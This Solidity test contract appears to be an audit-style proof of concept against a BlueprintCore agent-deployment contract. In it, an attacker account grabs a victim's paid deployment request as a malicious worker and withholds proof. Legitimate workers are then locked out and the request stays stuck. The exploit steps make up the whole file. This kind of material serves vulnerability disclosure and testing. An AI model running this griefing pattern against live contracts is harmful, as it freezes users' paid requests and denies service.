// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_509_L03_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant WORKER2 = address(0xC0FFEE);
    address constant ATTACKER = address(0xA77ACC);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(bytes32 pid) private returns (bytes32 req) {
        vm.prank(VICTIM);
        req = blueprint.createAgentWithToken(
            pid, "base64Proposal", address(0), "https://server.crestal.network", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setupPayment();

        // Request 1: legit worker2 accepts it (probe-before baseline)
        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _createAgent(pid1);

        vm.prank(WORKER2);
        bool okBefore = _probe(
            "workerAccept",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid1, req1))
        );
        assertTrue(okBefore, "before probe should succeed");

        // Request 2: fresh request that worker2 would accept
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _createAgent(pid2);

        // Malicious worker grabs request2 and withholds proof
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Fresh legitimate accept of request2 now reverts
        vm.prank(WORKER2);
        bool okAfter = _probe(
            "workerAccept",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid2, req2))
        );
        assertFalse(okAfter, "after probe should revert (DoS)");

        // Request is stuck in Pickup with attacker as worker
        (, address stuckWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(stuckWorker, ATTACKER, "request not stuck with attacker");
    }
}
